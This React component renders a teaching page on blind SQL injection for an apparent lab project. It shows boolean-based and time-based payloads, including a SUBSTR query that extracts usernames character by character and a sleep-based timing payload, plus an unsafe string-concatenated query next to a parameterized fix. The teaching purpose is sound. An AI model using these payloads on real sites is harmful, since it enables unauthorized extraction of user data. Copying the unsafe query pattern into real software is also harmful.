import React from 'react';
import { Link } from 'react-router-dom';
import { ArrowLeft, ShieldAlert, Terminal, Eye } from 'lucide-react';

// Custom lightweight syntax highlighter for controlled educational snippets
function highlightCode(code, lang) {
  if (!code) return '';
  
  // Escape HTML tags to prevent XSS and rendering issues
  let escaped = code
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');

  if (lang === 'Python') {
    const comments = [];
    const strings = [];

    // 1. Extract strings first (so we don't treat # inside strings as comments)
    escaped = escaped.replace(/(f?".*?"|f?'.*?'|f?""""""|f?''''')/g, (match) => {
      const placeholder = `___PYSTRING_${strings.length}___`;
      strings.push(match);
      return placeholder;
    });

    // 2. Extract comments starting with #
    escaped = escaped.replace(/(#[^\n]*)/g, (match) => {
      const placeholder = `___PYCOMMENT_${comments.length}___`;
      comments.push(match);
      return placeholder;
    });

    // 3. Highlight variables and common elements
    const vars = ['username', 'password', 'query', 'cursor'];
    vars.forEach(v => {
      const regex = new RegExp(`\\b(${v})\\b`, 'g');
      escaped = escaped.replace(regex, '<span class="text-code-variable font-semibold">$1</span>');
    });

    // 4. Highlight functions, methods, builtins
    escaped = escaped.replace(/\b(request\.form|db\.execute|cursor\.execute)\b/g, '<span class="text-code-function font-semibold">$1</span>');

    // 5. Restore comments with highlighting
    comments.forEach((commentText, index) => {
      const highlighted = `<span class="text-code-comment italic">${commentText}</span>`;
      escaped = escaped.replace(`___PYCOMMENT_${index}___`, highlighted);
    });

    // 6. Restore strings with highlighting
    strings.forEach((stringValue, index) => {
      let inner = stringValue;
      if (stringValue.startsWith('f')) {
        inner = stringValue.replace(/(\{.*?\})/g, '<span class="text-cyber-title font-mono font-normal">$1</span>');
      }
      const highlighted = `<span class="text-code-py-string">${inner}</span>`;
      escaped = escaped.replace(`___PYSTRING_${index}___`, highlighted);
    });
    
    return escaped;
  }

  if (lang === 'SQL') {
    // 1. Strings enclosed in single quotes
    escaped = escaped.replace(/('.*?')/g, '<span class="text-code-string font-semibold">$1</span>');

    // 2. Keywords
    const sqlKeywords = ['SELECT', 'FROM', 'WHERE', 'AND', 'OR', 'UNION', 'LIMIT', 'SUBSTR', 'CASE', 'WHEN', 'THEN', 'ELSE', 'END'];
    sqlKeywords.forEach(kw => {
      const regex = new RegExp(`\\b(${kw})\\b`, 'g');
      escaped = escaped.replace(regex, '<span class="text-code-keyword font-bold">$1</span>');
    });

    // 3. Comments starting with -- or /* ... */
    escaped = escaped.replace(/(--[^\n]*)/g, '<span class="text-code-comment italic">$1</span>');

    // 4. Highlight database and sleep functions
    escaped = escaped.replace(/\b(sleep|database)\b/g, '<span class="text-code-function font-semibold">$1</span>');

    return escaped;
  }

  return escaped;
}

// Reusable educational Code Box snippet component
function CodeBox({ lang, code }) {
  return (
    <div className="bg-cyber-pre border border-cyber-border/70 rounded-2xl overflow-hidden font-mono text-xs select-text my-3 shadow-md relative">
      <div className="px-4 pt-3 pb-1 flex items-center justify-between text-cyber-dim select-none border-b border-cyber-border/30">
        <div className="flex items-center gap-1.5 pb-1">
          <span className="text-xs text-cyber-dim/80">&lt;/&gt;</span>
          <span className="text-xs font-semibold text-cyber-dim tracking-wide">{lang}</span>
        </div>
      </div>
      <div 
        className="px-5 pb-5 pt-3 overflow-x-auto whitespace-pre leading-relaxed font-mono text-sm text-cyber-text"
        dangerouslySetInnerHTML={{ __html: highlightCode(code, lang) }}
      />
    </div>
  );
}

export default function BlindInjection() {
  return (
    <div className="space-y-8 select-none w-full">
      {/* Back Link */}
      <Link to="/instructions" className="inline-flex items-center gap-2 text-xs font-mono text-cyber-dim hover:text-cyber-blue transition-colors">
        <ArrowLeft className="w-3.5 h-3.5" />
        back to instructions dashboard
      </Link>

      {/* Header Info */}
      <div className="flex flex-col gap-2 border-b border-cyber-border/40 pb-6 w-full">
        <h1 className="text-3xl font-extrabold text-cyber-title tracking-wide uppercase">
          Blind SQL <span className="text-cyber-blue">Injection</span>
        </h1>
        <p className="text-cyber-text text-sm text-justify leading-relaxed font-medium">
          Extracting schemas byte-by-byte from quiet servers where no SQL errors or data results are visible.
        </p>
      </div>

      {/* Educational Explainer Content */}
      <div className="space-y-6">
        
        {/* Section 1: Introduction */}
        <div className="space-y-3">
          <h3 className="font-sans font-bold text-base text-cyber-title tracking-wider uppercase">
            Introduction
          </h3>
          <p className="text-sm text-cyber-text text-justify leading-relaxed">
            Blind SQL Injection is a type of SQL injection where the application does not directly display database errors or query results, but an attacker can still infer information by observing the application's behavior (true/false responses, delays, page changes, etc.).
          </p>

          <div className="grid grid-cols-1 md:grid-cols-2 gap-5 text-sm text-cyber-text pt-2">
            <div className="bg-cyber-black/70 border border-cyber-border/40 p-4 rounded-xl">
              <span className="text-[10px] font-bold text-cyber-red tracking-widest block uppercase border-b border-cyber-red/20 pb-2 mb-2">
                Instead of seeing output like:
              </span>
              <code className="text-xs font-mono text-cyber-red">SQL Error: syntax error near 'admin'</code>
            </div>
            <div className="bg-cyber-blue/5 border border-cyber-blue/20 p-4 rounded-xl">
              <span className="text-[10px] font-bold text-cyber-blue tracking-widest block uppercase border-b border-cyber-blue/20 pb-2 mb-2">
                The attacker sees indirect clues such as:
              </span>
              <ul className="list-disc pl-5 space-y-1 text-xs leading-normal">
                <li>Login succeeded vs failed</li>
                <li>Product found vs not found</li>
                <li>Different page content</li>
                <li>Response delays (e.g., page takes 5 seconds to load)</li>
              </ul>
            </div>
          </div>
        </div>

        {/* Section 2: Boolean-based attack */}
        <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 space-y-4">
          <h3 className="font-sans font-bold text-base text-cyber-title tracking-wider uppercase">
            Boolean-based attack
          </h3>

          <p className="text-sm text-cyber-text text-justify leading-relaxed">
            Imagine a vulnerable shopping website <strong className="text-cyber-blue-light">Golimar Shop</strong> with a search feature:
          </p>
          <div className="bg-cyber-black/50 p-3 rounded border border-cyber-border/30 text-xs font-mono select-all">
            https://golimar-shop.com/search?product=shirt
          </div>

          <p className="text-sm text-cyber-text">Backend query:</p>
          <CodeBox 
            lang="SQL" 
            code={`SELECT * FROM products
WHERE name = '$product';`}
          />

          <p className="text-sm text-cyber-text">Normal request:</p>
          <div className="bg-cyber-black/50 p-3 rounded border border-cyber-border/30 text-xs font-mono select-all mb-2">
            https://golimar-shop.com/search?product=shirt
          </div>
          <p className="text-sm text-cyber-text">Query becomes:</p>
          <CodeBox 
            lang="SQL" 
            code={`SELECT * FROM products
WHERE name='shirt';`}
          />

          <div className="space-y-4 pt-4 border-t border-cyber-border/40">
            <p className="text-sm text-cyber-text">Now an attacker injects:</p>
            <div className="bg-[#ff3a3a]/5 p-3 rounded border border-cyber-red/25 text-xs font-mono select-all">
              shirt' AND 1=1 --
            </div>
            <p className="text-sm text-cyber-text">Query:</p>
            <CodeBox 
              lang="SQL" 
              code={`SELECT * FROM products
WHERE name='shirt' AND 1=1 --';`}
            />
            <div className="bg-cyber-green/10 border border-cyber-green/30 text-cyber-green p-3 rounded font-mono text-xs font-bold">
              Result: Products appear on page ✅ (Condition is TRUE)
            </div>
          </div>

          <div className="space-y-4 pt-4 border-t border-cyber-border/40">
            <p className="text-sm text-cyber-text">Then attacker tries:</p>
            <div className="bg-[#ff3a3a]/5 p-3 rounded border border-cyber-red/25 text-xs font-mono select-all">
              shirt' AND 1=2 --
            </div>
            <p className="text-sm text-cyber-text">Query:</p>
            <CodeBox 
              lang="SQL" 
              code={`SELECT * FROM products
WHERE name='shirt' AND 1=2 --';`}
            />
            <div className="bg-cyber-red/10 border border-cyber-red/30 text-cyber-red p-3 rounded font-mono text-xs font-bold">
              Result: No products shown ❌ (Condition is FALSE)
            </div>
          </div>

          <p className="text-sm text-cyber-text text-justify font-semibold">
            From this behavior alone, the attacker learns that SQL injection exists.
          </p>
        </div>

        {/* Section 3: Interactive payload examples / Character-by-character exfiltration */}
        <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 space-y-4">
          <h3 className="font-sans font-bold text-base text-cyber-title tracking-wider uppercase">
            Interactive payload examples &amp; Character Extraction
          </h3>

          <p className="text-sm text-cyber-text text-justify leading-relaxed">
            The attacker may try:
          </p>
          <CodeBox 
            lang="SQL" 
            code={`shirt' AND SUBSTR(
    (SELECT username FROM users LIMIT 1),
    1,
    1
)='a' --`}
          />

          <div className="p-3.5 bg-cyber-black/70 border border-cyber-border/40 rounded-lg text-xs font-mono">
            <span className="text-cyber-blue-light font-bold">Meaning:</span> "Is the first letter of the first username equal to a?"
          </div>

          <div className="grid grid-cols-1 md:grid-cols-2 gap-4 text-xs font-mono text-center">
            <div className="p-3 bg-cyber-green/5 border border-cyber-green/20 text-cyber-green rounded font-bold">
              Products appear → TRUE
            </div>
            <div className="p-3 bg-cyber-red/5 border border-cyber-red/20 text-cyber-red rounded font-bold">
              Products disappear → FALSE
            </div>
          </div>

          <p className="text-sm text-cyber-text text-justify leading-relaxed">
            Then attacker changes the character check sequentially:
          </p>
          <div className="flex flex-wrap gap-2 text-xs font-mono">
            <span className="bg-cyber-input border border-cyber-border px-2 py-1 rounded">...='b'</span>
            <span className="bg-cyber-input border border-cyber-border px-2 py-1 rounded">...='c'</span>
            <span className="bg-cyber-input border border-cyber-border px-2 py-1 rounded">...='d'</span>
          </div>

          <p className="text-sm text-cyber-text">until the correct character is discovered. Repeating this process:</p>
          
          <div className="bg-cyber-black/70 border border-cyber-border/40 rounded-xl p-4 text-xs font-mono leading-relaxed space-y-1">
            <div>a → <span className="text-cyber-red">false</span></div>
            <div>b → <span className="text-cyber-red">false</span></div>
            <div>c → <span className="text-cyber-red">false</span></div>
            <div>d → <span className="text-cyber-green font-bold">true</span></div>
          </div>

          <p className="text-sm text-cyber-text text-justify leading-relaxed">
            The attacker discovers: <code className="bg-cyber-input border border-cyber-border text-cyber-blue-light font-mono px-1.5 py-0.5 rounded font-bold">First character = d</code>. Eventually, the full value <code className="bg-cyber-input border border-cyber-border text-cyber-blue-light font-mono px-1.5 py-0.5 rounded font-bold">admin</code> can be reconstructed one character at a time.
          </p>
        </div>

        {/* Section 4: Time-based attack */}
        <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 space-y-4">
          <h3 className="font-sans font-bold text-base text-cyber-title tracking-wider uppercase">
            Time-based attack
          </h3>

          <p className="text-sm text-cyber-text text-justify leading-relaxed">
            If page content never changes, attackers sometimes use delays to infer values:
          </p>

          <CodeBox 
            lang="SQL" 
            code={`shirt' AND CASE
WHEN (SUBSTR((SELECT database()),1,1)='g')
THEN sleep(5)
ELSE sleep(0)
END --`}
          />

          <div className="space-y-2 text-xs font-mono">
            <span className="text-[10px] font-bold text-cyber-dim uppercase tracking-wider block">Observed Server Behavior:</span>
            <div className="p-3 bg-cyber-green/5 border border-cyber-green/20 text-cyber-green rounded font-bold flex items-center justify-between">
              <span>Page responds after 5 seconds</span>
              <span>➜ First database letter is 'g'</span>
            </div>
            <div className="p-3 bg-cyber-dim/5 border border-cyber-border/20 text-cyber-dim rounded font-bold flex items-center justify-between">
              <span>Page responds immediately</span>
              <span>➜ FALSE payload</span>
            </div>
          </div>
        </div>

        {/* Danger block */}
        <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 space-y-4">
          <h3 className="font-sans font-bold text-base text-cyber-red tracking-wider uppercase flex items-center gap-2">
            <ShieldAlert className="w-5 h-5 text-cyber-red animate-pulse" />
            Why it is dangerous
          </h3>

          <p className="text-sm text-cyber-text text-justify leading-relaxed">
            Blind SQL Injection can still expose confidential information:
          </p>

          <ul className="list-disc pl-5 space-y-1.5 text-xs font-mono font-bold text-cyber-blue-light">
            <li>Usernames</li>
            <li>Password hashes</li>
            <li>Database names</li>
            <li>Table names</li>
            <li>Sensitive customer data</li>
          </ul>

          <p className="text-sm text-cyber-text text-justify leading-relaxed">
            even when the application hides SQL errors.
          </p>
        </div>

        {/* Section 5: Secure vs Vulnerable comparison & Prevention */}
        <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 space-y-4">
          <h3 className="font-sans font-bold text-base text-cyber-green tracking-wider uppercase">
            Prevention &amp; Comparison
          </h3>

          <ul className="list-disc pl-5 space-y-1.5 text-sm text-cyber-text leading-relaxed text-justify">
            <li>Use prepared statements / parameterized queries</li>
            <li>Use ORM frameworks</li>
            <li>Validate and sanitize inputs</li>
            <li>Disable detailed SQL errors</li>
            <li>Apply least-privilege database accounts</li>
          </ul>

          <div className="space-y-4 pt-3 border-t border-cyber-border/40">
            <div>
              <span className="text-xs font-mono font-bold text-cyber-red block uppercase tracking-wider mb-1">Unsafe:</span>
              <CodeBox 
                lang="Python" 
                code={`query = "SELECT * FROM users WHERE username = '" + username + "'"`}
              />
            </div>

            <div>
              <span className="text-xs font-mono font-bold text-cyber-green block uppercase tracking-wider mb-1">Safe:</span>
              <CodeBox 
                lang="Python" 
                code={`cursor.execute(
    "SELECT * FROM users WHERE username=?",
    (username,)
)`}
              />
            </div>
          </div>
        </div>

        {/* Context callout */}
        <div className="bg-cyber-blue/5 border border-cyber-blue/30 rounded-xl p-4 text-xs font-mono leading-relaxed text-cyber-blue-light flex gap-3 items-start">
          <ShieldAlert className="w-5 h-5 shrink-0 text-cyber-blue" />
          <div>
            <span className="font-bold text-cyber-title uppercase block mb-1">For your SQL Injection lab project, Blind SQL Injection is useful as a separate page:</span>
            This page provides detailed guidelines covering the Introduction, Boolean-based attacks, Time-based attacks, and Parameterization comparisons.
          </div>
        </div>
      </div>

      {/* Sandbox Redirection Card */}
      <div className="bg-cyber-card border border-cyber-border/70 rounded-2xl p-8 text-center space-y-5 shadow-2xl relative overflow-hidden">
        <span className="absolute top-0 left-0 right-0 h-[2px] bg-gradient-to-r from-transparent via-cyber-blue to-transparent" />
        <h3 className="font-sans font-extrabold text-lg text-cyber-title tracking-wider uppercase">
          Ready to Test the Vulnerability?
        </h3>
        <p className="text-sm text-cyber-text text-justify leading-relaxed text-center">
          Now that you understand how Boolean and Time-based Blind SQL injections occur, try exploiting the live backend environment in our hands-on simulator!
        </p>
        <div className="pt-2">
          <Link
            to="/blind-injection"
            className="inline-flex items-center gap-2 bg-cyber-blue hover:bg-cyber-blue-light text-white px-8 py-3.5 rounded-xl text-sm font-bold uppercase tracking-wider transition-all cursor-pointer shadow-[0_0_20px_rgba(26,106,255,0.3)] hover:shadow-[0_0_30px_rgba(26,106,255,0.5)] transform hover:-translate-y-0.5"
          >
            <Eye className="w-4 h-4" />
            Launch Blind SQL Injection Simulator
          </Link>
        </div>
      </div>
    </div>
  );
}
